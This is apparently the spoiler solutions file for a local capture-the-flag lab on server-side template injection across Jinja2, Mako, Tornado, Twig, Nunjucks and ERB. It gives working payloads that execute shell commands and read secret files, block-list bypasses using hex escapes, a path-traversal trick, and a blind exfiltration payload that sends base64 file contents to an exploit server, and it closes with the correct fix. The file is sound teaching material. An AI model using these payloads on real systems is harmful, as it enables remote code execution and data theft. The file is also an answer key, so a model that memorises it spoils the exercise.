# Solutions · Server-side template injection (Confetti)

Spoilers. Flags are random for every new container, so this file shows how each key is read.
`tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8200` · Exploit server: `http://localhost:8201`

Paste the payloads into the box of each tool, or send them with:

```bash
t() { curl -s "http://127.0.0.1:8200/api/$1" --data-urlencode "text=$2"; }
```

| # | Tool | Engine | How you can tell | Key |
|---|------|--------|------------------|-----|
| 1 | Invitation | Jinja2 | `{{7*7}}` is 49 | `config.PRINT_API_KEY`, in the context |
| 2 | Thank-you note | Jinja2 | `{{7*'7'}}` is 7777777 | `/srv/confetti/thanks/secret.txt` |
| 3 | RSVP card | Mako | `${7*7}` is 49, errors say `mako.exceptions` | `/srv/confetti/rsvp/secret.txt` |
| 4 | Countdown banner | Tornado | errors mention `<string>.generated.py` | `/srv/confetti/countdown/secret.txt` |
| 5 | Seating card | Twig | `{{7*'7'}}` is 49, errors say `Twig\Error` | `/srv/confetti/seating/secret.txt` |
| 6 | Party page | Nunjucks | `{{7*'7'}}` is 49, errors start `(unknown path)` | `/srv/confetti/partypage/secret.txt` |
| 7 | Gift labels | ERB | `<%= 7*7 %>` is 49 | `/srv/confetti/labels/secret.txt` |
| 8 | Signature | Jinja2 + block list | "Signatures cannot contain '.'" | `/srv/confetti/signature/secret.txt` |
| 9 | Reminder email | Jinja2, blind | always "Queued" | `/srv/confetti/reminder/secret.txt` |
| 10 | Newsletter | Jinja2 sandbox | `SecurityError` | `/srv/confetti/newsletter/secret.txt` |

---

## 1 · Invitation

```
{{ config }}
```

## 2 · Thank-you note

```
{{ cycler.__init__.__globals__.os.popen('cat /srv/confetti/thanks/secret.txt').read() }}
```

`cycler` is a class Jinja2 gives every template. Its `__init__` is a function defined in
`jinja2/utils.py`, and that module imports `os`.

## 3 · RSVP card

```
${open('/srv/confetti/rsvp/secret.txt').read()}
```

## 4 · Countdown banner

```
{% import os %}{{ os.popen('cat /srv/confetti/countdown/secret.txt').read() }}
```

## 5 · Seating card

```
{{ ['cat /srv/confetti/seating/secret.txt']|map('system')|join }}
```

Or without a shell: `{{ {'/srv/confetti/seating/secret.txt':1}|keys|map('file_get_contents')|join }}`.

## 6 · Party page

```
{{ range.constructor("return global.process.mainModule.require('child_process').execSync('cat /srv/confetti/partypage/secret.txt')")() }}
```

## 7 · Gift labels

```
<%= File.read('/srv/confetti/labels/secret.txt') %>
```

## 8 · Signature

Refused: `_`, `.`, `[`, `]` and the words os, popen, import, class, config, self, open, eval,
exec. The `attr` filter reaches attributes without a dot, and `\x..` escapes inside strings
spell the forbidden characters without typing them.

```
{{ lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('get')('\x6fs')|attr('p\x6fpen')('cat /srv/confetti/signature/secret\x2etxt')|attr('read')() }}
```

## 9 · Reminder email

Prove it runs (the answer takes three seconds longer):

```
{{ cycler.__init__.__globals__.os.popen('sleep 3').read() }}
```

Then send the key to the exploit server and read its log (`http://localhost:8201`):

```
{{ cycler.__init__.__globals__.os.popen('curl -s "http://localhost:8201/leak?d=$(base64 -w0 /srv/confetti/reminder/secret.txt)"').read() }}
```

```bash
curl -s http://localhost:8201/_/state.json | grep -o 'leak?d=[A-Za-z0-9+/=]*' | head -1 | cut -d= -f2- | base64 --decode
```

## 10 · Newsletter

`{{ ''.__class__.__mro__ }}` raises `jinja2.exceptions.SecurityError`: the sandbox is real, and
none of the payloads above gets through it. `{{ fmt }}` prints
`<Formatter: money(amount), date(day), partial(name)>`. `partial` reads a file from
`/srv/confetti/newsletter/partials/`:

```
{{ fmt.partial('../secret.txt') }}     ->  No such file or directory: '/srv/confetti/newsletter/partials/secret.txt'
```

The `../` was removed. It is removed once, so write it in a way that leaves one behind:

```
{{ fmt.partial('....//secret.txt') }}
```

---

## The fix

All ten tools make the same mistake: `Template("Dear " + name)`. The fix is the same for all
of them: a fixed template and the customer's text as a variable,
`Template("Dear {{ name }}").render(name=name)`. A block list (tool 8) only chooses which
payload works, and a sandbox (tool 10) is only as good as the helpers handed to it.
